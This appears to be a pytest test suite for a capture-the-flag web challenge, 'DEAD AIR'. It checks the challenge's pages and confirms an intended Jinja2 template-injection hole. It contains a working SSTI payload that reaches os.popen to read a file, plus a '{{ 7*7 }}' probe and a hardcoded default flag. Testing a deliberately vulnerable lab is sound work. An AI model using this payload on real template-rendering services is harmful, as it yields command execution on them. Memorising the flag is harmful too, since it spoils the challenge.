"""
Automated tests for VICE SIGNAL 99.6: DEAD AIR.

The flag is never committed to the repo -- it only ever exists on disk once
baked into a build (via the CTF_FLAG build arg / .env in challenge/) or, for
this local test run, written to challenge/flag.txt from the CTF_FLAG
environment variable by the fixture below. This mirrors how the real
deployment works: no flag.txt sitting in source control.

Run with:
    CTF_FLAG='ARC{some_test_flag}' python -m pytest tests/
(falls back to a default test flag if CTF_FLAG is unset)
"""
import os
import sys

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
CHALLENGE_DIR = os.path.join(REPO_ROOT, "challenge")
FLAG_PATH = os.path.join(CHALLENGE_DIR, "flag.txt")

sys.path.insert(0, CHALLENGE_DIR)

import pytest

import app as app_module

SSTI_PAYLOAD = (
    "{% for c in ''.__class__.__mro__[1].__subclasses__() %}"
    "{% if c.__name__ == 'Cycler' %}"
    "{{ c.__init__.__globals__['os'].popen('cat challenge/flag.txt').read() }}"
    "{% endif %}"
    "{% endfor %}"
)

EXPECTED_FLAG = os.environ.get(
    "CTF_FLAG", "ARC{dead_air_vice_signal_996_52bb5c9b44ebd859}"
)


@pytest.fixture(scope="module", autouse=True)
def flag_file():
    """Write the flag to disk for the duration of the test run, then remove
    it -- the repo itself never ships a committed flag.txt."""
    os.makedirs(CHALLENGE_DIR, exist_ok=True)
    with open(FLAG_PATH, "w") as f:
        f.write(EXPECTED_FLAG + "\n")
    try:
        yield
    finally:
        if os.path.exists(FLAG_PATH):
            os.remove(FLAG_PATH)


@pytest.fixture
def client():
    app_module.app.testing = True
    return app_module.app.test_client()


def test_home_page_loads(client):
    resp = client.get("/")
    assert resp.status_code == 200
    assert b"Signal unavailable" in resp.data


def test_schedule_page_loads(client):
    resp = client.get("/schedule")
    assert resp.status_code == 200
    assert b"Dead Air Block" in resp.data


def test_diagnostics_hints_present_but_no_flag(client):
    resp = client.get("/diagnostics")
    assert resp.status_code == 200
    assert b"caption-engine" in resp.data
    assert EXPECTED_FLAG.encode() not in resp.data


def test_preview_page_loads(client):
    resp = client.get("/transmission/preview")
    assert resp.status_code == 200


def test_preview_does_not_leak_flag_before_exploitation(client):
    resp = client.get("/")
    assert EXPECTED_FLAG.encode() not in resp.data
    resp = client.get("/transmission/preview")
    assert EXPECTED_FLAG.encode() not in resp.data
    resp = client.get("/schedule")
    assert EXPECTED_FLAG.encode() not in resp.data


def test_benign_caption_is_not_evaluated_as_html(client):
    resp = client.post("/transmission/preview", data={"caption": "hello world"})
    assert resp.status_code == 200
    assert b"hello world" in resp.data


def test_ssti_math_probe_confirms_vulnerability(client):
    resp = client.post("/transmission/preview", data={"caption": "{{ 7*7 }}"})
    assert resp.status_code == 200
    assert b"49" in resp.data


def test_ssti_exploit_recovers_flag(client):
    resp = client.post("/transmission/preview", data={"caption": SSTI_PAYLOAD})
    assert resp.status_code == 200
    assert EXPECTED_FLAG.encode() in resp.data
